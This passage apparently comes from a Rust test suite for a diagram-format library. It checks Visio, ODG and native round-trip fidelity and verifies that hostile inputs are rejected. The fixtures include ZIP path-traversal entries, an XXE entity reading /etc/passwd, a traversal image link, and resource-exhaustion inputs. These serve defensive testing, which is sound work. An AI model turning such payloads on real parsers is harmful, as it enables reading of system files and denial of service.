            ("visio/_rels/document.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="../../../evil.xml"/></Relationships>"#),
        ]);
        if vsdx::read(&page_trav).is_ok() {
            return Err("document rels path traversal accepted".into());
        }

        let bad_entry = minimal_pkg(&[
            ("_rels/.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#),
            ("../escape.bin", b"BAD"),
            ("visio/../../escape2.bin", b"BAD2"),
        ]);
        let (doc, loaded) = vsdx::read(&bad_entry).map_err(|e| format!("bad entry failed: {e}"))?;
        if !doc.opaque_parts.is_empty() {
            return Err("traversal ZIP entry leaked into opaque_parts".into());
        }
        if !loaded.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("missing Kind::Dropped report for invalid ZIP path".into());
        }
        Ok(())
    });

    // 12. Truncated ZIP & truncated XML fuzz sweep
    r.run("truncated-zip-and-xml-no-panics", || {
        let rich = build_rich_diagram();
        let valid_zip = vsdx::write(&rich, Vec::new()).map_err(|e| e.to_string())?;
        for cut in (0..valid_zip.len()).step_by(17) {
            let _ = vsdx::read(&valid_zip[..cut]);
        }
        // Truncated XML inside valid ZIP.
        let trunc_xml = wrap_single_page(
            r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"><StyleSheets><StyleSheet"#,
            "<PageContents/>",
            None,
        );
        if vsdx::read(&trunc_xml).is_ok() {
            return Err("truncated XML was accepted".into());
        }
        Ok(())
    });

    // 13. Corrupt `.odiagram` and `.ostencil` containers
    r.run("corrupt-odiagram-and-ostencil-refused", || {
        let rich = build_rich_diagram();
        let native = write_diagram(&rich, None).map_err(|e| e.to_string())?;
        for cut in (0..native.len()).step_by(19) {
            if read_diagram(&native[..cut]).is_ok() {
                return Err(format!("truncated .odiagram at {cut} was accepted"));
            }
        }
        // Flip bytes across the native container to test CRC & wire validation.
        for pos in (0..native.len()).step_by(31) {
            let mut mutated = native.clone();
            mutated[pos] ^= 0xA5;
            let _ = read_diagram(&mutated);
        }
        if read_diagram(b"NOT_AN_OFFICINA_FILE").is_ok() {
            return Err("garbage bytes accepted by read_diagram".into());
        }
        if read_stencil(&native).is_ok() {
            return Err(".odiagram accepted by read_stencil (wrong DocKind)".into());
        }
        Ok(())
    });

    // 14. Full `.vsdx` / `.vsdm` / `.vstx` / `.vstm` / `.vssx` / `.vssm` round-trip fidelity
    r.run("roundtrip-vsdx-vsdm-vstx-vssx-fidelity", || {
        let orig = build_rich_diagram();

        // `.vsdm` round-trip: preserves VBA, OLE, external data, comments, windows, formulas, Shape Data, masters, layers, connects.
        let vsdm_bytes = vsdx::write_kind(&orig, VsdxKind::Vsdm, Vec::new()).map_err(|e| e.to_string())?;
        let (rt, loaded) = vsdx::read(&vsdm_bytes).map_err(|e| e.to_string())?;
        if loaded.kind != Some(VsdxKind::Vsdm) {
            return Err(format!("expected Vsdm, got {:?}", loaded.kind));
        }
        let orig_vba = orig.opaque_parts.iter().find(|p| p.path == "visio/vbaProject.bin").ok_or("orig vba")?;
        let rt_vba = rt.opaque_parts.iter().find(|p| p.path == "visio/vbaProject.bin").ok_or("rt vba missing")?;
        if rt_vba.data != orig_vba.data {
            return Err("VBA payload did not round-trip byte-for-byte".into());
        }
        if !loaded.report.lines().iter().any(|l| l.starts_with("inert\t") && l.contains("VBA")) {
            return Err("missing Kind::Inert report for VBA".into());
        }
        // Double round-trip through `.odiagram` -> `.vsdm` -> `read`.
        let odiagram = write_diagram(&rt, None).map_err(|e| e.to_string())?;
        let rt_native = read_diagram(&odiagram).map_err(|e| e.to_string())?;
        let vsdm_bytes2 = vsdx::write_kind(&rt_native, VsdxKind::Vsdm, Vec::new()).map_err(|e| e.to_string())?;
        let (rt2, _) = vsdx::read(&vsdm_bytes2).map_err(|e| e.to_string())?;

        let p1 = rt2.page(1).ok_or("missing page 1")?;
        if p1.back_page != Some(2) || p1.layers.len() != 2 || p1.connects.len() != 2 {
            return Err("page metadata/layers/connects lost in double round-trip".into());
        }
        let s1 = p1.shape(1).ok_or("missing shape 1")?;
        if s1.cells.get("Width").and_then(|c| c.formula.as_deref()) != Some("GUARD(2.5 in)") {
            return Err("Width formula not preserved verbatim".into());
        }
        if s1.cells.get("Height").and_then(|c| c.formula.as_deref()) != Some("No Formula") {
            return Err("No Formula not preserved".into());
        }
        if s1.cells.get("Angle").and_then(|c| c.formula.as_deref()) != Some("Inh") {
            return Err("Inh formula not preserved".into());
        }
        if s1.properties.len() != 1 || s1.properties[0].value != "420.00" || s1.properties[0].prop_type != PropType::Currency {
            return Err("Shape Data Property lost".into());
        }
        if s1.opaque_cells.get("OpaqueDirect").and_then(|c| c.val.as_str()) != Some("roundtrip-ok") {
            return Err("opaque_cells lost".into());
        }
        if s1.opaque_sections.len() != 1 || s1.opaque_sections[0].name != "ActionTag" {
            return Err("opaque_sections lost".into());
        }
        if s1.text.plain_string() != "Ingest Service1" {
            return Err(format!("text mismatch: {:?}", s1.text.plain_string()));
        }
        if s1.geoms.len() != 2 || s1.geoms[1].rows.len() != 13 {
            return Err("geometry rows mismatch".into());
        }
        let rt2_vba = rt2.opaque_parts.iter().find(|p| p.path == "visio/vbaProject.bin").ok_or("rt2 vba missing")?;
        if rt2_vba.data != orig_vba.data {
            return Err("VBA payload drifted on double round-trip".into());
        }

        // Plain `.vsdx` strips VBA while keeping everything else.
        let vsdx_bytes = vsdx::write(&rt2, Vec::new()).map_err(|e| e.to_string())?;
        let (rt_plain, loaded_plain) = vsdx::read(&vsdx_bytes).map_err(|e| e.to_string())?;
        if loaded_plain.kind != Some(VsdxKind::Vsdx) {
            return Err("expected Vsdx kind".into());
        }
        if rt_plain.opaque_parts.iter().any(|p| p.path.ends_with("vbaProject.bin")) {
            return Err("plain .vsdx should strip vbaProject.bin".into());
        }

        // `.vstx` & `.vstm` templates.
        let vstx_bytes = vsdx::write_kind(&orig, VsdxKind::Vstx, Vec::new()).map_err(|e| e.to_string())?;
        let (_, l_vstx) = vsdx::read(&vstx_bytes).map_err(|e| e.to_string())?;
        if l_vstx.kind != Some(VsdxKind::Vstx) {
            return Err("expected Vstx kind".into());
        }
        let vstm_bytes = vsdx::write_kind(&orig, VsdxKind::Vstm, Vec::new()).map_err(|e| e.to_string())?;
        let (_, l_vstm) = vsdx::read(&vstm_bytes).map_err(|e| e.to_string())?;
        if l_vstm.kind != Some(VsdxKind::Vstm) {
            return Err("expected Vstm kind".into());
        }

        // `.vssx` & `.vssm` stencils + `.ostencil` native codec.
        let stencil = Stencil {
            name: "Corpus Stencil".into(),
            theme: orig.theme.clone(),
            masters: orig.masters.clone(),
            media: orig.media.clone(),
        };
        let vssx_bytes = vsdx::write_stencil(&stencil, Vec::new()).map_err(|e| e.to_string())?;
        let (st_rt, l_vssx) = vsdx::read_stencil(&vssx_bytes).map_err(|e| e.to_string())?;
        if l_vssx.kind != Some(VsdxKind::Vssx) || st_rt.masters.len() != 2 {
            return Err("vssx stencil round-trip failed".into());
        }
        let ost = write_stencil(&st_rt).map_err(|e| e.to_string())?;
        let ost_rt = read_stencil(&ost).map_err(|e| e.to_string())?;
        if ost_rt.masters.len() != 2 {
            return Err(".ostencil round-trip failed".into());
        }
        Ok(())
    });

    // 15. Visio 2011 core namespace + TIFF -> PNG normalization
    r.run("visio-2011-namespace-and-tiff-normalization", || {
        let tiff = tiny_tiff_2x1();
        let pkg = minimal_pkg(&[
            ("[Content_Types].xml", br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="tif" ContentType="image/tiff"/></Types>"#),
            ("_rels/.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2011/1/core"/>"#),
            ("visio/_rels/document.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/></Relationships>"#),
            ("visio/pages/pages.xml", br#"<?xml version="1.0"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2011/1/core" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="P1"><Rel r:id="rId1"/></Page></Pages>"#),
            ("visio/pages/_rels/pages.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#),
            ("visio/pages/page1.xml", br#"<?xml version="1.0"?><PageContents xmlns="http://schemas.microsoft.com/office/visio/2011/1/core" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Shapes><Shape ID="1" Type="Foreign"><ForeignData><Rel r:id="rId1"/></ForeignData></Shape></Shapes></PageContents>"#),
            ("visio/pages/_rels/page1.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="../media/pic.tif"/></Relationships>"#),
            ("visio/media/pic.tif", &tiff),
        ]);
        let (doc, _) = vsdx::read(&pkg).map_err(|e| e.to_string())?;
        if doc.media.len() != 1 || doc.media[0].mime != "image/png" || !doc.media[0].bytes.starts_with(b"\x89PNG\r\n\x1a\n") {
            return Err("TIFF was not normalized to PNG".into());
        }
        Ok(())
    });

    // 16. Must-fix #1 regression: hostile multi-byte UTF-8 in 8-byte hex color strings must never panic
    r.run("multibyte-utf8-hex-no-panic", || {
        let doc_xml = r#"<?xml version="1.0" encoding="UTF-8"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Colors><ColorEntry IX="0" RGB="€€ab"/></Colors></VisioDocument>"#;
        let page_xml = r##"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Cell N="FillForegnd" V="€€ab" U="STR"/><Cell N="LineColor" V="#€€ab" U="STR"/></Shape></Shapes></PageContents>"##;
        let pkg = wrap_single_page(doc_xml, page_xml, None);
        let (doc, _) = vsdx::read(&pkg).map_err(|e| format!("failed on utf8 hex: {e}"))?;
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&native).map_err(|e| e.to_string())?;
        Ok(())
    });

    // 17. Must-fix #2 regression: duplicate Shape ID="4294967295" (u32::MAX) must terminate cleanly
    r.run("duplicate-u32-max-shape-id-terminates", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let page_xml = r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="4294967295"/><Shape ID="4294967295"/><Shape ID="1"/></Shapes></PageContents>"#;
        let pkg = wrap_single_page(doc_xml, page_xml, None);
        let (doc, _) = vsdx::read(&pkg).map_err(|e| format!("failed: {e}"))?;
        if doc.pages[0].shapes.len() != 3 {
            return Err(format!("expected 3 shapes, got {}", doc.pages[0].shapes.len()));
        }
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let rt = read_diagram(&native).map_err(|e| e.to_string())?;
        if rt.pages[0].shapes.len() != 3 {
            return Err("native round-trip lost shapes".into());
        }
        Ok(())
    });

    // 18. Must-fix #3 regression: cell-less <Row> elements cannot bypass opaque XML budgets
    r.run("empty-row-opaque-section-budget-enforced", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let long_name = "N".repeat(900);
        let long_type = "T".repeat(900);
        let mut page_xml = String::from(
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Section N="UnmodeledBig">"#,
        );
        for _ in 0..500 {
            page_xml.push_str(&format!(r#"<Row N="{long_name}" T="{long_type}"/>"#));
        }
        page_xml.push_str("</Section></Shape></Shapes></PageContents>");
        let pkg = wrap_single_page(doc_xml, &page_xml, None);
        let (doc, loaded) = vsdx::read(&pkg).map_err(|e| format!("failed: {e}"))?;
        if !loaded.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped for oversized empty-row opaque section".into());
        }
        let native = write_diagram(&doc, None).map_err(|e| format!("write_diagram: {e}"))?;
        let _ = read_diagram(&native).map_err(|e| format!("read_diagram: {e}"))?;
        Ok(())
    });

    // 19. Must-fix #4 regression: extreme finite floats (1e308) on LineWeight/angle/spacing never poison .odiagram with Inf
    r.run("extreme-float-lineweight-angle-spacing-no-inf-poison", || {
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let page_xml = r##"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1">
            <Cell N="LineWeight" V="1e308"/>
            <Cell N="FillGradientEnabled" V="1"/>
            <Cell N="FillGradientDir" V="0"/>
            <Cell N="FillGradientAngle" V="1e308"/>
            <Section N="FillGradient">
                <Row IX="0"><Cell N="GradientStopColor" V="#FF0000"/><Cell N="GradientStopPosition" V="0"/></Row>
                <Row IX="1"><Cell N="GradientStopColor" V="#0000FF"/><Cell N="GradientStopPosition" V="1"/></Row>
            </Section>
            <Section N="Character"><Row IX="0"><Cell N="Size" V="1e308"/></Row></Section>
            <Section N="Paragraph"><Row IX="0"><Cell N="SpBefore" V="1e308"/><Cell N="SpAfter" V="1e308"/></Row></Section>
        </Shape></Shapes></PageContents>"##;
        let pkg = wrap_single_page(doc_xml, page_xml, None);
        let (doc, _) = vsdx::read(&pkg).map_err(|e| format!("failed: {e}"))?;
        let native = write_diagram(&doc, None).map_err(|e| format!("write_diagram: {e}"))?;
        let _ = read_diagram(&native).map_err(|e| format!("read_diagram: {e}"))?;
        Ok(())
    });

    // 20. Must-fix #5 regression: >4 KiB cell string & >1 KiB content type -> clean .odiagram round-trip
    r.run("oversized-cell-str-and-content-type-wire-compatible", || {
        let huge_str = "S".repeat(10_000);
        let huge_ct = format!("application/vnd.custom.{}", "x".repeat(2_000));
        let ct_xml = format!(
            r#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.main+xml"/><Override PartName="/visio/custom.bin" ContentType="{huge_ct}"/></Types>"#
        );
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let page_xml = format!(
            r#"<PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Cell N="CustomLong" V="{huge_str}" U="STR"/></Shape></Shapes></PageContents>"#
        );
        let pkg = minimal_pkg(&[
            ("[Content_Types].xml", ct_xml.as_bytes()),
            ("_rels/.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", doc_xml.as_bytes()),
            ("visio/_rels/document.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/></Relationships>"#),
            ("visio/pages/pages.xml", br#"<?xml version="1.0"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="P1"><Rel r:id="rId1"/></Page></Pages>"#),
            ("visio/pages/_rels/pages.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#),
            ("visio/pages/page1.xml", page_xml.as_bytes()),
            ("visio/custom.bin", b"OPAQUE-DATA"),
        ]);
        let (doc, loaded) = vsdx::read(&pkg).map_err(|e| format!("failed: {e}"))?;
        if !loaded.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped for truncated >4 KiB cell string".into());
        }
        let native = write_diagram(&doc, None).map_err(|e| format!("write_diagram: {e}"))?;
        let rt = read_diagram(&native).map_err(|e| format!("read_diagram: {e}"))?;
        if rt.opaque_parts.is_empty() || rt.opaque_parts[0].content_type.len() > MAX_NAME_BYTES {
            return Err("opaque part content_type was not bounded to MAX_NAME_BYTES".into());
        }
        Ok(())
    });

    // 21. Should-fix #6/#7/#9 regression: TextBkgnd=0 transparent, Master FlipX F="Inh" & 1D override preserved, Cell Del="1"
    r.run("text-bkgnd-zero-master-inh-and-cell-del", || {
        let mut doc = Diagram::new();
        let mut m_conn = Shape::new_connector(1, 0.0, 0.0, 2.0, 0.0);
        m_conn.xform.flip_x = true;
        doc.masters.push(Master {
            id: 7,
            name: "DynConn".into(),
            prompt: String::new(),
            unique_id: "{7}".into(),
            master_type: MasterType::Normal,
            shapes: vec![m_conn],
            root_shapes: vec![1],
            icon_png: None,
        });
        let doc_xml = r#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let pkg = minimal_pkg(&[
            ("[Content_Types].xml", br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.main+xml"/></Types>"#),
            ("_rels/.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#),
            ("visio/document.xml", doc_xml.as_bytes()),
            ("visio/_rels/document.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/masters" Target="masters/masters.xml"/><Relationship Id="rId2" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/></Relationships>"#),
            ("visio/masters/masters.xml", br#"<?xml version="1.0"?><Masters xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Master ID="7" Name="DynConn"><Rel r:id="rId1"/></Master></Masters>"#),
            ("visio/masters/_rels/masters.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/master" Target="master1.xml"/></Relationships>"#),
            ("visio/masters/master1.xml", br#"<?xml version="1.0"?><MasterContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1"><Cell N="FlipX" V="1"/><Cell N="BeginX" V="0"/><Cell N="BeginY" V="0"/><Cell N="EndX" V="2"/><Cell N="EndY" V="0"/><Cell N="ShapeRouteStyle" V="1"/></Shape></Shapes></MasterContents>"#),
            ("visio/pages/pages.xml", br#"<?xml version="1.0"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="P1"><Rel r:id="rId1"/></Page></Pages>"#),
            ("visio/pages/_rels/pages.xml.rels", br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#),
            ("visio/pages/page1.xml", br#"<?xml version="1.0"?><PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes><Shape ID="1" Master="7"><Cell N="FlipX" V="" F="Inh"/><Cell N="ShapeRouteStyle" V="2"/><Cell N="TextBkgnd" V="0"/><Cell N="CustomDel" V="1" Del="1"/></Shape><Shape ID="2"><Cell N="TextBkgnd" V="2"/></Shape><Shape ID="3"><Cell N="TextBkgnd" V="0" U="STR"/></Shape></Shapes></PageContents>"#),
        ]);
        let (rt, _) = vsdx::read(&pkg).map_err(|e| e.to_string())?;
        let s1 = rt.pages[0].shape(1).ok_or("shape 1")?;
        if !s1.xform.flip_x {
            return Err("empty FlipX F=\"Inh\" clobbered master flip_x=true".into());
        }
        if s1.line_1d.map(|l| l.route_style) != Some(2) {
            return Err("master-inherited 1D ShapeRouteStyle override was lost".into());
        }
        if s1.style.text_bkgnd.is_some() {
            return Err("TextBkgnd=0 should be None (transparent)".into());
        }
        if !s1.opaque_cells.get("CustomDel").is_some_and(|c| c.del) {
            return Err("Del=\"1\" not read on cell".into());
        }
        let s2 = rt.pages[0].shape(2).ok_or("shape 2")?;
        if s2.style.text_bkgnd != Some(Color::PaletteIndex(1)) {
            return Err(format!("TextBkgnd=2 expected PaletteIndex(1), got {:?}", s2.style.text_bkgnd));
        }
        let s3 = rt.pages[0].shape(3).ok_or("shape 3")?;
        if s3.style.text_bkgnd.is_some() {
            return Err("TextBkgnd=\"0\" U=\"STR\" should be None (transparent)".into());
        }
        // Round-trip via write -> read to verify Del="1" and TextBkgnd PaletteIndex offset!
        let written = vsdx::write(&rt, Vec::new()).map_err(|e| e.to_string())?;
        let (rt2, _) = vsdx::read(&written).map_err(|e| e.to_string())?;
        let s1_2 = rt2.pages[0].shape(1).ok_or("shape 1 rt2")?;
        if !s1_2.opaque_cells.get("CustomDel").is_some_and(|c| c.del) {
            return Err("Del=\"1\" lost on write round-trip".into());
        }
        let s2_2 = rt2.pages[0].shape(2).ok_or("shape 2 rt2")?;
        if s2_2.style.text_bkgnd != Some(Color::PaletteIndex(1)) {
            return Err(format!("TextBkgnd PaletteIndex(1) drifted on write round-trip: {:?}", s2_2.style.text_bkgnd));
        }
        let _ = doc;
        Ok(())
    });

    // 22. ODG 1.3 round-trip fidelity + ODF encryption (`launch::protect`/`unprotect`)
    r.run("odg-roundtrip-fidelity-and-odf-encryption", || {
        let orig = build_rich_diagram();
        let odg_bytes = odg::write(&orig, Vec::new()).map_err(|e| e.to_string())?;

        // ODF 1.3 §3.3: mimetype must be the first ZIP entry, stored uncompressed.
        let arch = Archive::open(&odg_bytes).map_err(|e| e.to_string())?;
        if arch.entries.first().map(|e| e.name.as_str()) != Some("mimetype") {
            return Err("ODG first ZIP entry is not 'mimetype'".into());
        }
        let mt = arch.read(&arch.entries[0]).map_err(|e| e.to_string())?;
        if mt != odg::MIME_ODG.as_bytes() {
            return Err("ODG mimetype mismatch".into());
        }

        // Read back, verify core structure, and double round-trip through `.odiagram`.
        let (rt, loaded) = odg::read(&odg_bytes).map_err(|e| e.to_string())?;
        if loaded.pages < 2 || loaded.shapes < 4 {
            return Err(format!("ODG round-trip lost pages/shapes: {} / {}", loaded.pages, loaded.shapes));
        }
        let fg = rt.pages.iter().find(|p| !p.is_background).ok_or("missing foreground page")?;
        if fg.connects.len() != 2 {
            return Err(format!("ODG expected 2 connects, got {}", fg.connects.len()));
        }
        if fg.back_page.is_none() {
            return Err("ODG master-page background link lost".into());
        }
        if !fg.shapes.iter().any(|s| s.kind == ShapeKind::Group) {
            return Err("ODG group shape lost".into());
        }
        if rt.media.is_empty() {
            return Err("ODG embedded Picture lost".into());
        }

        let native = write_diagram(&rt, None).map_err(|e| e.to_string())?;
        let rt_native = read_diagram(&native).map_err(|e| e.to_string())?;
        let odg_bytes2 = odg::write(&rt_native, Vec::new()).map_err(|e| e.to_string())?;
        let (rt2, _) = odg::read(&odg_bytes2).map_err(|e| e.to_string())?;
        if rt2.pages.is_empty() {
            return Err("ODG double round-trip produced 0 pages".into());
        }

        // Verify `launch::protect("odg", ...)` / `launch::unprotect("odg", ...)` uses ODF encryption.
        let enc = launch::protect("odg", &odg_bytes, "atrium-pass").map_err(|e| e.to_string())?;
        if launch::unprotect("odg", enc.clone(), None).is_ok() {
            return Err("encrypted ODG opened without password".into());
        }
        let dec = launch::unprotect("odg", enc, Some("atrium-pass"))?;
        let (dec_doc, _) = odg::read(&dec).map_err(|e| e.to_string())?;
        if dec_doc.title != orig.title {
            return Err("decrypted ODG title mismatch".into());
        }
        Ok(())
    });

    // 23. ODG adversarial: corrupt/truncated ZIP, DTD/XXE, NaN/Inf, deep groups, oversized text/layers, traversal picture, cyclic styles
    r.run("odg-adversarial-corrupt-dtd-nan-limits", || {
        // Corrupt / garbage / truncated sweep.
        if odg::read(b"NOT_A_ZIP").is_ok() {
            return Err("garbage bytes accepted by odg::read".into());
        }
        let valid = odg::write(&build_rich_diagram(), Vec::new()).map_err(|e| e.to_string())?;
        for cut in (0..valid.len()).step_by(23) {
            let _ = odg::read(&valid[..cut]);
        }

        // DTD / XXE in content.xml and styles.xml refused.
        let dtd = r#"<?xml version="1.0"?><!DOCTYPE office:document-content [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>"#;
        let dtd_odg = minimal_pkg(&[
            ("mimetype", odg::MIME_ODG.as_bytes()),
            ("content.xml", format!("{dtd}<office:document-content/>").as_bytes()),
        ]);
        if odg::read(&dtd_odg).is_ok() {
            return Err("ODG content.xml DTD was accepted".into());
        }
        let dtd_styles = minimal_pkg(&[
            ("mimetype", odg::MIME_ODG.as_bytes()),
            ("styles.xml", format!("{dtd}<office:document-styles/>").as_bytes()),
            ("content.xml", br#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page/></office:drawing></office:body></office:document-content>"#),
        ]);
        if odg::read(&dtd_styles).is_ok() {
            return Err("ODG styles.xml DTD was accepted".into());
        }

        // NaN / Inf / huge coords refused.
        for bad in ["NaNcm", "Infcm", "-Infcm", "1e308cm"] {
            let content = format!(
                r#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page><draw:rect svg:x="{bad}" svg:y="1cm" svg:width="2cm" svg:height="2cm"/></draw:page></office:drawing></office:body></office:document-content>"#
            );
            let pkg = minimal_pkg(&[("content.xml", content.as_bytes())]);
            if odg::read(&pkg).is_ok() {
                return Err(format!("ODG non-finite/huge coord '{bad}' was accepted"));
            }
        }

        // Deep <draw:g> nesting (>32) refused.
        let mut deep_g = String::from(r#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page>"#);
        for _ in 0..40 {
            deep_g.push_str("<draw:g>");
        }
        deep_g.push_str(r#"<draw:rect svg:x="1cm" svg:y="1cm" svg:width="1cm" svg:height="1cm"/>"#);
        for _ in 0..40 {
            deep_g.push_str("</draw:g>");
        }
        deep_g.push_str("</draw:page></office:drawing></office:body></office:document-content>");
        if odg::read(&minimal_pkg(&[("content.xml", deep_g.as_bytes())])).is_ok() {
            return Err("ODG 40-deep nested <draw:g> was accepted".into());
        }

        // Oversized layer count (>256) refused.
        let mut many_layers = String::from(r#"<?xml version="1.0"?><office:document-styles><office:master-styles><draw:layer-set>"#);
        for i in 0..300 {
            many_layers.push_str(&format!(r#"<draw:layer draw:name="L{i}"/>"#));
        }
        many_layers.push_str("</draw:layer-set></office:master-styles></office:document-styles>");
        let min_content = br#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page/></office:drawing></office:body></office:document-content>"#;
        if odg::read(&minimal_pkg(&[("styles.xml", many_layers.as_bytes()), ("content.xml", min_content)])).is_ok() {
            return Err("ODG >256 layers was accepted".into());
        }

        // Path traversal picture href & cyclic style inheritance handled safely with Report notes.
        let cyc_styles = br#"<?xml version="1.0"?><office:document-styles><office:styles><style:style style:name="S1" style:family="graphic" style:parent-style-name="S2"/><style:style style:name="S2" style:family="graphic" style:parent-style-name="S1"/></office:styles></office:document-styles>"#;
        let trav_content = br#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page><draw:frame draw:style-name="S1" svg:x="1cm" svg:y="1cm" svg:width="2cm" svg:height="2cm"><draw:image xlink:href="../../etc/passwd"/></draw:frame></draw:page></office:drawing></office:body></office:document-content>"#;
        let (doc_safe, loaded_safe) = odg::read(&minimal_pkg(&[("styles.xml", cyc_styles), ("content.xml", trav_content)])).map_err(|e| e.to_string())?;
        if !doc_safe.media.is_empty() {
            return Err("path traversal picture leaked into media".into());
        }
        let lines = loaded_safe.report.lines();
        if !lines.iter().any(|l| l.starts_with("dropped\t")) || !lines.iter().any(|l| l.starts_with("approximate\t")) {
            return Err("missing Report notes for traversal picture and cyclic style".into());
        }
        Ok(())
    });

    // 24. SVG round-trip (`officina_diagram::svg::write_page_svg` -> `svg::read` -> `.odiagram`)
    r.run("svg-roundtrip-from-diagram-writer", || {
        let mut doc = Diagram::new();
        doc.title = "SVG Roundtrip".into();
        let mut page = Page::new(1, "Canvas");
        page.width_in = 10.0;
        page.height_in = 6.0;

